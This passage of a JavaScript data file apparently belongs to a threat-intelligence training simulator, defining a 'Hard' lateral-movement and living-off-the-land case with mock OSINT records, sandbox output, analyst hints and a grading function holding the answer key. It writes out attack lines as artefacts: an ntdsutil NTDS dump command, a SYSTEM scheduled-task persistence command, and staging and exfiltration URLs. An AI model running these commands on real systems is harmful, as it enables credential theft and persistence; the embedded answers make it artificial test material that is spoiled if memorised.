        { port: 443, proto: 'tcp', product: 'Caddy / Exfil Gate', banner: 'HTTP/1.1 405 Method Not Allowed\nServer: Caddy\nX-Drop-Zone: bg-sofia-02\nTLS CN: sync-telemetry-bg.org' }
      ]
    }
  };

  const shodanAliases = {
    'dl-sysupdate.org': '195.133.40.172',
    'sync-telemetry-bg.org': '185.234.219.55'
  };

  const dns = {
    'dl-sysupdate.org': { A: ['195.133.40.172'], TXT: ['"v=spf1 -all"'], MX: [], NS: ['ns1.adriavps.rs.'], ttl: 180 },
    'sync-telemetry-bg.org': { A: ['185.234.219.55'], TXT: ['"v=spf1 -all"'], MX: [], NS: ['ns1.balkanhost.bg.'], ttl: 180 }
  };

  const geoip = {
    '195.133.40.172': {
      ip: '195.133.40.172',
      city: 'Belgrade',
      country: 'Serbia (RS)',
      lat: 44.7866,
      lon: 20.4489,
      asn: 'AS209372',
      org: 'AdriaVPS d.o.o.',
      verdict: 'malicious',
      context: 'Certutil staging server hosting netdiag.dll and psexec.exe (dl-sysupdate.org).'
    },
    '185.234.219.55': {
      ip: '185.234.219.55',
      city: 'Sofia',
      country: 'Bulgaria (BG)',
      lat: 42.6977,
      lon: 23.3219,
      asn: 'AS202425',
      org: 'BalkanHost EOOD',
      verdict: 'malicious',
      context: 'Secondary C2 exfiltration drop server receiving 12.8 MB NTDS dump from DC-01 (sync-telemetry-bg.org).'
    },
    '20.190.159.68': {
      ip: '20.190.159.68',
      city: 'Redmond, WA',
      country: 'United States (US)',
      lat: 47.674,
      lon: -122.1215,
      asn: 'AS8075',
      org: 'Microsoft Corporation',
      verdict: 'clean',
      context: 'Routine Windows Update traffic.'
    }
  };

  // Terminal `strings` artifacts
  const strings = {
    'netdiag.dll': {
      name: 'netdiag.dll (C:\\Users\\Public\\netdiag.dll)',
      lines: [
        'Run',
        'https://dl-sysupdate.org/bin/psexec.exe',
        'https://sync-telemetry-bg.org/sync/upload',
        '185.234.219.55',
        '\\\\JUMP-HOST-01\\ADMIN$',
        '\\\\DC-01\\ADMIN$',
        'PSEXESVC',
        'SysDiagHealthSync',
        'ntdsutil.exe "ac i ntds" "ifm" "create full C:\\ProgramData\\ntds_bak" q q',
        'C:\\ProgramData\\ntds_bak'
      ]
    },
    [NETDIAG_SHA256]: {
      name: 'netdiag.dll (' + NETDIAG_SHA256 + ')',
      lines: [
        'Run',
        'https://dl-sysupdate.org/bin/psexec.exe',
        'https://sync-telemetry-bg.org/sync/upload',
        '185.234.219.55',
        'SysDiagHealthSync',
        'PSEXESVC',
        'C:\\ProgramData\\ntds_bak'
      ]
    }
  };

  // Terminal `curl -I` HTTP HEAD responses
  const httpHeaders = {
    'https://dl-sysupdate.org/bin/netdiag.dll': [
      'HTTP/1.1 200 OK',
      'Date: Sun, 29 Nov 2026 01:40:12 GMT',
      'Server: nginx/1.25.3',
      'Content-Type: application/octet-stream',
      'Content-Length: 201114',
      'X-Loader-Profile: lotl-stage1',
      'X-Served-By: bg-edge-04',
      'Cache-Control: no-store'
    ],
    'dl-sysupdate.org': [
      'HTTP/1.1 403 Forbidden',
      'Date: Sun, 29 Nov 2026 01:40:15 GMT',
      'Server: nginx/1.25.3',
      'X-Loader-Profile: lotl-stage1',
      'Content-Type: text/plain'
    ],
    '195.133.40.172': [
      'HTTP/1.1 301 Moved Permanently',
      'Server: nginx/1.25.3',
      'Location: https://dl-sysupdate.org/bin/netdiag.dll',
      'X-Loader-Profile: lotl-stage1'
    ],
    'sync-telemetry-bg.org': [
      'HTTP/1.1 405 Method Not Allowed',
      'Date: Sun, 29 Nov 2026 01:41:02 GMT',
      'Server: Caddy',
      'Allow: POST',
      'X-Drop-Zone: bg-sofia-02'
    ],
    '185.234.219.55': [
      'HTTP/1.1 405 Method Not Allowed',
      'Server: Caddy',
      'Allow: POST',
      'X-Drop-Zone: bg-sofia-02'
    ]
  };

  const sandbox = {
    [NETDIAG_SHA256]: {
      sha256: NETDIAG_SHA256,
      filename: 'netdiag.dll',
      threatLabel: 'Trojan.Win64.LotLLoader.Gen',
      verdict: 'malicious',
      score: 94,
      fileType: 'Win64 DLL (Unsigned)',
      size: '196.4 KB',
      environment: 'Windows Server 2022 x64 · Detonated 120s',
      processTree: [
        { depth: 0, name: 'rundll32.exe', pid: 6490, cmdline: 'rundll32.exe C:\\Users\\Public\\netdiag.dll,Run' },
        { depth: 1, name: 'schtasks.exe', pid: 6512, cmdline: 'schtasks.exe /create /tn "SysDiagHealthSync" /tr "rundll32.exe C:\\Users\\Public\\netdiag.dll,Run" /sc onstart /ru SYSTEM /f' }
      ],
      networkActivity: [
        { type: 'DNS A', dest: 'sync-telemetry-bg.org', details: 'Resolved -> 185.234.219.55' },
        { type: 'HTTPS POST', dest: '185.234.219.55:443', details: 'POST /sync/upload (12.8 MB NTDS IFM archive)' }
      ],
      persistence: [
        { kind: 'Scheduled Task', path: '\\SysDiagHealthSync', value: 'rundll32.exe C:\\Users\\Public\\netdiag.dll,Run (SYSTEM onstart)' }
      ],
      strings: strings['netdiag.dll'].lines
    }
  };

  /* ------------------------------------------------------------------------
     4. TeamChat Onboarding & High-Level Directional Hard Hints
     ------------------------------------------------------------------------ */
  const teamchat = {
    triageChannelName: 'inc-2026-11-triage',
    triageTopic: 'CRITICAL // 4-Host Lateral Movement & LotL Intrusion (Hard)',
    triageMessages: [
      {
        author: 'SOC-Automation',
        initials: 'SA',
        role: 'SOAR Bot',
        kind: 'system',
        time: '01:39',
        body:
          '[CRITICAL INC-2026-11] Event ID 7045 (PSEXESVC) & anomalous credential tooling detected across OPS-WKSTN-03, JUMP-HOST-01, FILE-SRV-02, and DC-01. 80 events queued.'
      },
      {
        author: 'Marek Novák',
        initials: 'MN',
        role: 'Lead CTI Analyst',
        kind: 'mentor',
        time: '06:45',
        body:
          'This is a Hard-level multi-host LotL case. Use `Ctrl+K`, Terminal (`grep -E`, `strings`, `curl -I`), and the new **Intel Graph** to map the lateral movement hops and separate IT maintenance noise from the real adversary.'
      }
    ],
    dmMessages: [
      {
        author: 'Marek Novák',
        initials: 'MN',
        role: 'Lead CTI Analyst',
        kind: 'mentor',
        time: '06:46',
        body:
          'Welcome to INC-2026-11 ("Lateral Movement & Living-off-the-Land" — Hard).\n\n' +
          'We have 80 events spanning 4 hosts (`OPS-WKSTN-03`, `JUMP-HOST-01`, `FILE-SRV-02`, `DC-01`) with Sunday maintenance noise mixed in. You have the full toolkit now: **Intel Graph** for mapping hops, Terminal upgrades (`grep -E "<regex>" logs`, `strings`, `curl -I`), and `Ctrl+K` Command Palette.\n\n' +
          'Hints are higher-level at Hard difficulty — verify every hop chronologically and pin key entities to Intel Graph as you build the attack path.'
      }
    ],
    hints: [
      {
        id: 'c5-filter',
        question: 'How do I cut through 80 events quickly?',
        reply:
          'Rule out routine `svc-inventory` and `svc-backup` activity using Mail Client first. Then run `grep -E "certutil|wmic|7045|ntdsutil|schtasks" logs` in Terminal (or use LogViewer Regex mode) to surface the LotL pivot chain chronologically.'
      },
      {
        id: 'c5-lateral',
        question: 'How do I map the lateral movement path accurately?',
        reply:
          'Follow the timestamps and source IPs across Event IDs `4688`, `4624` (Type 3), `5140` (`ADMIN$`), and `7045`. Look at which host first downloaded a binary via `certutil`, which host it jumped to via `wmic process call create`, and which jump server reached `DC-01`.'
      },
      {
        id: 'c5-artifacts',
        question: 'How can I inspect the downloaded DLL and staging server?',
        reply:
          'In Terminal, try `strings netdiag.dll` and `curl -I https://dl-sysupdate.org/bin/netdiag.dll` — then corroborate both external domains/IPs in OSINT Browser (VirusTotal, WHOIS, GeoIP Map, Malware Sandbox).'
      }
    ]
  };

  /* ------------------------------------------------------------------------
     5. Case 11 Evaluation & Report Schema
     ------------------------------------------------------------------------ */
  const evaluation = {
    fields: [
      {
        key: 'patientZero',
        label: 'Initial Compromised Host (Patient Zero)',
        hint: 'Hostname or IP',
        placeholder: 'e.g. OPS-WKSTN-03',
        stixType: 'host'
      },
      {
        key: 'lateralTarget',
        label: 'Lateral Movement Path / Target Domain Controller',
        hint: 'e.g. OPS-WKSTN-03 -> JUMP-HOST-01 -> DC-01',
        placeholder: 'Enter target DC or full lateral movement path...',
        stixType: 'host'
      },
      {
        key: 'c2Infra',
        label: 'Staging / C2 URL, Domain, or IP',
        hint: 'Primary or Exfil C2',
        placeholder: 'Enter staging/C2 domain, URL, or IP...',
        stixType: 'url_or_file'
      },
      {
        key: 'persistenceTask',
        label: 'LotL Persistence Scheduled Task Name',
        hint: 'From schtasks / EID 4698',
        placeholder: 'Enter malicious Scheduled Task name...',
        stixType: 'persistence'
      }
    ],
    mitreOptions: [
      {
        id: 'T1105',
        name: 'Ingress Tool Transfer',
        tactic: 'Command and Control',
        correct: true,
        reason: 'certutil.exe downloaded netdiag.dll and psexec.exe from https://dl-sysupdate.org.'
      },
      {
        id: 'T1047',
        name: 'Windows Management Instrumentation',
        tactic: 'Execution',
        correct: true,
        reason: 'wmic.exe /node:10.42.10.5 process call create executed remote code on JUMP-HOST-01.'
      },
      {
        id: 'T1021.002',
        name: 'Remote Services: SMB/Windows Admin Shares',
        tactic: 'Lateral Movement',
        correct: true,
        reason: 'JUMP-HOST-01 accessed ADMIN$ shares on FILE-SRV-02 and DC-01 and installed PSEXESVC (EID 7045).'
      },
      {
        id: 'T1053.005',
        name: 'Scheduled Task/Job: Scheduled Task',
        tactic: 'Persistence',
        correct: true,
        reason: 'schtasks.exe created SYSTEM startup task SysDiagHealthSync on DC-01 (EID 4698).'
      },
      {
        id: 'T1003',
        name: 'OS Credential Dumping',
        tactic: 'Credential Access',
        correct: true,
        reason: 'ntdsutil.exe created an Active Directory IFM dump in C:\\ProgramData\\ntds_bak on DC-01.'
      },
      {
        id: 'T1566.001',
        name: 'Spearphishing Attachment',
        tactic: 'Initial Access',
        correct: false,
        reason: 'No spearphishing email attachment was part of INC-2026-11.'
      },
      {
        id: 'T1486',
        name: 'Data Encrypted for Impact',
        tactic: 'Impact',
        correct: false,
        reason: 'The intruder dumped AD credentials and staged/exfiltrated data without deploying ransomware.'
      }
    ],
    recommendedTlp: 'TLP:AMBER',
    tlpOptions: [
      { value: 'TLP:CLEAR', label: 'TLP:CLEAR — Unlimited disclosure' },
      { value: 'TLP:GREEN', label: 'TLP:GREEN — Limited to community' },
      { value: 'TLP:AMBER', label: 'TLP:AMBER — Limited to organization / need-to-know' },
      { value: 'TLP:RED', label: 'TLP:RED — Eyes and ears only (named recipients)' }
    ],
    evaluate: function (draft, normalize, normalizePayload) {
      const items = [];

      // 1. Patient Zero
      const pz = String(draft.patientZero || '').trim().toLowerCase();
      if (pz === 'ops-wkstn-03' || pz === '10.42.18.31' || pz.includes('ops-wkstn-03')) {
        items.push({
          label: 'Initial Compromised Host (Patient Zero)',
          status: 'pass',
          detail: 'Accurate. OPS-WKSTN-03 (10.42.18.31) was Patient Zero where mshta/cmd discovery and certutil download began.'
        });
      } else {
        items.push({
          label: 'Initial Compromised Host (Patient Zero)',
          status: 'miss',
          detail: pz
            ? 'Check the earliest malicious LotL events (01:14–01:15 UTC) — ignore the authorized 01:02 UTC svc-inventory WMIC sweep.'
            : 'Missing. Identify the first host executing LotL discovery and certutil tool transfer.'
        });
      }

      // 2. Lateral Target / Path
      const lt = String(draft.lateralTarget || '').trim().toLowerCase();
      if (lt.includes('dc-01') || lt.includes('10.42.0.5')) {
        items.push({
          label: 'Lateral Movement Path / Target Domain Controller',
          status: 'pass',
          detail: 'Accurate. Confirmed lateral progression via JUMP-HOST-01 to Domain Controller DC-01 (PSEXESVC + NTDS dump).'
        });
      } else {
        items.push({
          label: 'Lateral Movement Path / Target Domain Controller',
          status: 'miss',
          detail: lt
            ? 'Trace the hops past JUMP-HOST-01 using Event IDs 5140 (ADMIN$) and 7045 (PSEXESVC) to find the ultimate Domain Controller target.'
            : 'Missing. Map the lateral movement chain ending at the compromised Domain Controller.'
        });
      }

      // 3. Staging / C2 Infrastructure
      const c2Raw = normalizePayload(draft.c2Infra);
      const c2Norm = normalize(draft.c2Infra);
      const validC2 = ['dl-sysupdate.org', '195.133.40.172', 'sync-telemetry-bg.org', '185.234.219.55'];
      if (
        validC2.includes(c2Norm) ||
        validC2.some((v) => c2Raw.includes(v))
      ) {
        items.push({
          label: 'Staging / C2 URL, Domain, or IP',
          status: 'pass',
          detail: 'Accurate. Verified malicious LotL staging/exfiltration infrastructure corroborated via curl -I, WHOIS, and GeoIP.'
        });
      } else {
        items.push({
          label: 'Staging / C2 URL, Domain, or IP',
          status: 'miss',
          detail: c2Raw
            ? 'Submitted value does not match the certutil staging host or DC-01 exfiltration C2.'
            : 'Missing. Extract the external domain/URL/IP from the certutil command or DC-01 outbound upload.'
        });
      }

      // 4. Persistence Task Name
      const pt = String(draft.persistenceTask || '').trim().toLowerCase();
      if (pt.includes('sysdiaghealthsync')) {
        items.push({
          label: 'LotL Persistence Scheduled Task Name',
          status: 'pass',
          detail: 'Accurate. Identified SYSTEM startup scheduled task `SysDiagHealthSync` registered on DC-01 (EID 4698).'
        });
      } else if (pt.includes('meridianfilebackup')) {
        items.push({
          label: 'LotL Persistence Scheduled Task Name',
          status: 'miss',
          detail: 'False lead! `MeridianFileBackup` is the authorized Sunday backup job (`svc-backup`). Search for `schtasks /create` or Event ID 4698.'
        });
      } else {
        items.push({
          label: 'LotL Persistence Scheduled Task Name',
          status: 'miss',
          detail: pt
            ? 'Does not match the malicious scheduled task created on DC-01. Use `grep -E "schtasks|4698" logs` in Terminal.'
            : 'Missing. Locate the malicious scheduled task created on DC-01 for persistence.'
        });
      }

      return items;
    }
  };

  /* ------------------------------------------------------------------------
     Attach & Register Case 11
     ------------------------------------------------------------------------ */
  const case05Data = {
    caseId: 'INC-2026-11',
    shortLabel: 'INC-2026-11 — Lateral Movement & LotL (Hard)',
    title: 'Lateral Movement & Living-off-the-Land (LotL)',
    difficulty: 'Hard',
    affectedAsset: 'OPS-WKSTN-03 -> JUMP-HOST-01 -> FILE-SRV-02 / DC-01',
    hqLocation: { label: 'Meridian HQ (Frankfurt, DE)', lat: 50.1109, lon: 8.6821 },
    emails: emails,
    logs: logs,
    osint: {
      virustotal: virustotal,
      whois: whois,
      shodan: shodan,
      shodanAliases: shodanAliases,
      dns: dns,
      geoip: geoip,
      sandbox: sandbox,
      strings: strings,
      httpHeaders: httpHeaders
    },
    teamchat: teamchat,
    evaluation: evaluation
  };

  CTIOS.data = CTIOS.data || {};
  CTIOS.data.case05 = case05Data;
  if (typeof CTIOS.registerCase === 'function') {
    CTIOS.registerCase(case05Data);
  }
})(window);
